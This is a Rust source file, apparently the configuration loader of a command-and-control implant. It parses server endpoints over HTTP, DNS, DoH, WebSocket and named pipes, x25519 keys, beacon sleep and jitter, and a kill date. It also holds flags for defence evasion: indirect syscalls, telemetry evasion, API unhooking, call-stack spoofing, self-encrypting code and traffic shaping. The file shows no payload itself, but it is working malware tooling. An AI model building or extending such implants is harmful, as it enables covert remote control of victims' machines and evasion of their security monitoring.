use std::collections::BTreeMap;
use std::fs;
use std::path::PathBuf;
use std::time::Duration;

use base64::Engine;
use serde::Deserialize;
use serde_json::Value;

const STANDARD: base64::engine::general_purpose::GeneralPurpose = base64::engine::general_purpose::STANDARD;

#[derive(Debug, Clone, Deserialize, Default)]
pub struct ImplantConfig {
    #[serde(default)]
    pub listener_id: String,
    #[serde(default)]
    pub server_url: String,
    #[serde(default)]
    pub implant_uuid: String,
    #[serde(default)]
    pub key_id: String,
    #[serde(default)]
    pub private_key: String,
    #[serde(default)]
    pub server_public_key: String,
    #[serde(default)]
    pub server_key_epoch: u32,
    #[serde(default)]
    pub cold_root_public_key: String,
    #[serde(default)]
    pub sleep_sec: u32,
    #[serde(default)]
    pub jitter_pct: u32,
    #[serde(default)]
    pub checkin_delay_sec: u32,
    #[serde(default)]
    pub drip_delay_ms: u32,
    #[serde(default)]
    pub env_guard: String,
    #[serde(default)]
    pub indirect_syscall: bool,
    #[serde(default)]
    pub telemetry_evasion: bool,
    #[serde(default)]
    pub api_unhook: bool,
    #[serde(default)]
    pub call_stack_spoof: bool,
    #[serde(default)]
    pub text_self_encrypt: bool,
    #[serde(default)]
    pub kill_date_unix: i64,
    #[serde(default)]
    pub max_concurrent_tasks: u32,
    #[serde(default)]
    pub rekey_after_sec: u32,
    #[serde(default)]
    pub rekey_after_bytes: u64,
    #[serde(default)]
    pub tls_fingerprint: Option<Value>,
    #[serde(default)]
    pub proxy_url: Option<String>,
    #[serde(default)]
    pub endpoints: Vec<EndpointConfig>,
    #[serde(default)]
    pub edge: Option<EdgeClientConfig>,
    #[serde(default)]
    pub beacon_shaping: Option<BeaconShapingConfig>,
    #[serde(skip)]
    pub config_path: String,
}

#[derive(Debug, Clone, Default)]
pub struct EndpointState {
    pub url: String,
    pub transport: String,
    pub priority: u32,
}

#[derive(Debug, Clone, Deserialize, Default)]
pub struct EdgeProfileConfig {
    #[serde(default)]
    pub version: u32,
    pub spec: crate::shaping::Profile,
}

#[derive(Debug, Clone, Deserialize, Default)]
pub struct EdgeClientConfig {
    #[serde(default)]
    pub gate_key: String,
    #[serde(default)]
    pub profiles: Vec<EdgeProfileConfig>,
}

#[derive(Debug, Clone, Deserialize, Default)]
pub struct BeaconShapingConfig {
    #[serde(default)]
    pub gate_key: String,
    #[serde(default)]
    pub version: u32,
    pub spec: crate::shaping::Profile,
}

#[derive(Debug, Clone, Deserialize, Default)]
pub struct EndpointConfig {
    #[serde(default)]
    pub url: String,
    #[serde(default)]
    pub transport: String,
    #[serde(default)]
    pub priority: u32,
}

#[derive(Debug, Clone)]
pub struct Keys {
    pub static_private: [u8; 32],
    pub static_public: [u8; 32],
    pub peer_static: [u8; 32],
    pub cold_root: Option<[u8; 32]>,
}

fn decode_fixed<const N: usize>(value: &str, what: &str) -> Result<[u8; N], String> {
    let raw = STANDARD
        .decode(value.trim())
        .map_err(|e| format!("config: decode {what}: {e}"))?;
    if raw.len() != N {
        return Err(format!("config: {what} must be {N} bytes, got {}", raw.len()));
    }
    let mut out = [0u8; N];
    out.copy_from_slice(&raw);
    Ok(out)
}

impl ImplantConfig {
    pub fn load(path: Option<&str>) -> Result<Self, String> {
        if let Some(p) = path.filter(|p| !p.trim().is_empty()) {
            let raw = fs::read_to_string(p).map_err(|e| format!("config: read {p}: {e}"))?;
            let mut cfg: ImplantConfig = serde_json::from_str(&raw).map_err(|e| format!("config: parse {p}: {e}"))?;
            cfg.config_path = p.to_string();
            return cfg.validate();
        }
        let embedded = env!("WORKHORSE_EMBEDDED_CONFIG_B64");
        if !embedded.is_empty() {
            let raw = STANDARD
                .decode(embedded)
                .map_err(|e| format!("config: decode embedded config: {e}"))?;
            let mut cfg: ImplantConfig =
                serde_json::from_slice(&raw).map_err(|e| format!("config: parse embedded: {e}"))?;
            cfg.config_path = "implant.json".into();
            return cfg.validate();
        }
        let mut cfg: ImplantConfig = serde_json::from_str(
            &fs::read_to_string("implant.json").map_err(|e| format!("config: read implant.json: {e}"))?,
        )
        .map_err(|e| format!("config: parse implant.json: {e}"))?;
        cfg.config_path = "implant.json".into();
        cfg.validate()
    }

    fn validate(mut self) -> Result<Self, String> {
        if self.implant_uuid.trim().is_empty() {
            return Err("config: implant_uuid required".into());
        }
        if self.server_url.trim().is_empty() && self.endpoints.is_empty() {
            return Err("config: server_url or endpoints required".into());
        }
        if self.sleep_sec == 0 {
            self.sleep_sec = 1;
        }
        if self.jitter_pct == 0 {
            self.jitter_pct = 10;
        }
        if self.checkin_delay_sec > 3600 {
            return Err("config: checkin_delay_sec must be <= 3600".into());
        }
        if self.drip_delay_ms > 1000 {
            return Err("config: drip_delay_ms must be <= 1000".into());
        }
        let env_guard = crate::envguard::Mode::parse(&self.env_guard)?;
        self.env_guard = if env_guard == crate::envguard::Mode::Off {
            String::new()
        } else {
            env_guard.as_str().to_string()
        };
        if self.max_concurrent_tasks == 0 {
            self.max_concurrent_tasks = 4;
        }
        if self.max_concurrent_tasks > 32 {
            self.max_concurrent_tasks = 32;
        }
        let _ = decode_fixed::<32>(&self.private_key, "private_key")?;
        let _ = decode_fixed::<32>(&self.server_public_key, "server_public_key")?;
        if !self.cold_root_public_key.trim().is_empty() {
            let _ = decode_fixed::<32>(&self.cold_root_public_key, "cold_root_public_key")?;
        }
        if let Some(raw) = self.proxy_url.as_ref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
            let _ = crate::proxy::ProxyConfig::parse(raw)?;
            self.proxy_url = Some(raw.to_string());
        } else {
            self.proxy_url = None;
        }
        let _ = crate::tls::TlsFingerprintConfig::parse_option(&self.tls_fingerprint)?;
        if self.edge.is_some() && self.beacon_shaping.is_some() {
            return Err("config: edge and beacon_shaping are mutually exclusive".into());
        }
        if let Some(edge) = self.edge.as_mut() {
            let _ = decode_fixed::<32>(&edge.gate_key, "edge.gate_key")?;
            if edge.profiles.is_empty() {
                return Err("config: edge config requires at least one profile".into());
            }
            for (i, p) in edge.profiles.iter_mut().enumerate() {
                p.spec
                    .normalize()
                    .map_err(|e| format!("config: edge profile[{i}]: {e}"))?;
            }
        }
        if let Some(b) = self.beacon_shaping.as_mut() {
            let _ = decode_fixed::<32>(&b.gate_key, "beacon_shaping.gate_key")?;
            b.spec
                .normalize()
                .map_err(|e| format!("config: beacon_shaping profile: {e}"))?;
            if b.spec.paths.is_empty() || b.spec.methods.is_empty() {
                return Err("config: beacon_shaping profile requires method and path".into());
            }
            if b.version == 0 {
                b.version = 1;
            }
        }
        Ok(self)
    }

    pub fn keys(&self) -> Result<Keys, String> {
        let static_private = decode_fixed::<32>(&self.private_key, "private_key")?;
        let static_public = x25519_dalek::x25519(static_private, x25519_dalek::X25519_BASEPOINT_BYTES);
        let peer_static = decode_fixed::<32>(&self.server_public_key, "server_public_key")?;
        let cold_root = if self.cold_root_public_key.trim().is_empty() {
            None
        } else {
            Some(decode_fixed::<32>(&self.cold_root_public_key, "cold_root_public_key")?)
        };
        Ok(Keys { static_private, static_public, peer_static, cold_root })
    }

    pub fn peer_static_epoch(&self) -> u32 {
        if self.server_key_epoch == 0 { 1 } else { self.server_key_epoch }
    }

    pub fn effective_rekey_after_sec(&self) -> u32 {
        if self.rekey_after_sec == 0 { 6 * 60 * 60 } else { self.rekey_after_sec }
    }

    pub fn effective_rekey_after_bytes(&self) -> u64 {
        if self.rekey_after_bytes == 0 { 64 << 20 } else { self.rekey_after_bytes }
    }

    pub fn kill_date_reached(&self, now_unix: i64) -> bool {
        self.kill_date_unix > 0 && now_unix > self.kill_date_unix
    }

    pub fn checkin_delay(&self) -> Duration {
        Duration::from_secs(self.checkin_delay_sec as u64)
    }

    pub fn env_guard_mode(&self) -> crate::envguard::Mode {
        crate::envguard::Mode::parse(&self.env_guard).unwrap_or(crate::envguard::Mode::Off)
    }

    pub fn derive_transport(url: &str, explicit: &str) -> String {
        let tr = explicit.trim().to_lowercase();
        if !tr.is_empty() {
            return match tr.as_str() {
                "dohs" | "doh+http" => "doh".to_string(),
                other => other.to_string(),
            };
        }
        let lower = url.trim().to_lowercase();
        if lower.starts_with("ws://") || lower.starts_with("wss://") {
            "ws".into()
        } else if lower.starts_with("tcp://") {
            "tcp".into()
        } else if lower.starts_with("doh://") || lower.starts_with("dohs://") || lower.starts_with("doh+http://") {
            "doh".into()
        } else if lower.starts_with("dns://") {
            "dns".into()
        } else if lower.starts_with("pipe://") || lower.starts_with(r"\\.\pipe\") {
            "pipe".into()
        } else {
            "http".into()
        }
    }

    pub fn endpoint_states(&self) -> Vec<EndpointState> {
        let mut list: Vec<EndpointState> = Vec::new();
        for e in &self.endpoints {
            let uri = e.url.trim().trim_end_matches('/').to_string();
            if uri.is_empty() {
                continue;
            }
            let mut transport = Self::derive_transport(&uri, &e.transport);
            if self.edge.is_some() && e.transport.trim().is_empty() && transport == "http" {
                transport = "edge".into();
            }
            list.push(EndpointState { transport, url: uri, priority: e.priority });
        }
        if list.is_empty() && !self.server_url.trim().is_empty() {
            let uri = self.server_url.trim().trim_end_matches('/').to_string();
            let mut transport = Self::derive_transport(&uri, "");
            if self.edge.is_some() && transport == "http" {
                transport = "edge".into();
            }
            list.push(EndpointState { transport, url: uri, priority: 0 });
        }
        list.sort_by_key(|e| e.priority);
        list
    }

    /// HTTP-family carrier base URLs in configured order.
    pub fn http_endpoints(&self) -> Vec<String> {
        self.endpoint_states()
            .into_iter()
            .filter(|e| e.transport == "http" && (e.url.starts_with("http://") || e.url.starts_with("https://")))
            .map(|e| e.url)
            .collect()
    }

    pub fn target_host(&self) -> Option<String> {
        let first = self.endpoint_states().into_iter().next()?;
        if first.transport == "pipe" {
            return Some("pipe.local".into());
        }
        url::Url::parse(&first.url).ok()?.host_str().map(|s| s.to_string())
    }
}

pub fn key_map(prefix: &str) -> BTreeMap<String, PathBuf> {
    let _ = prefix;
    BTreeMap::new()
}
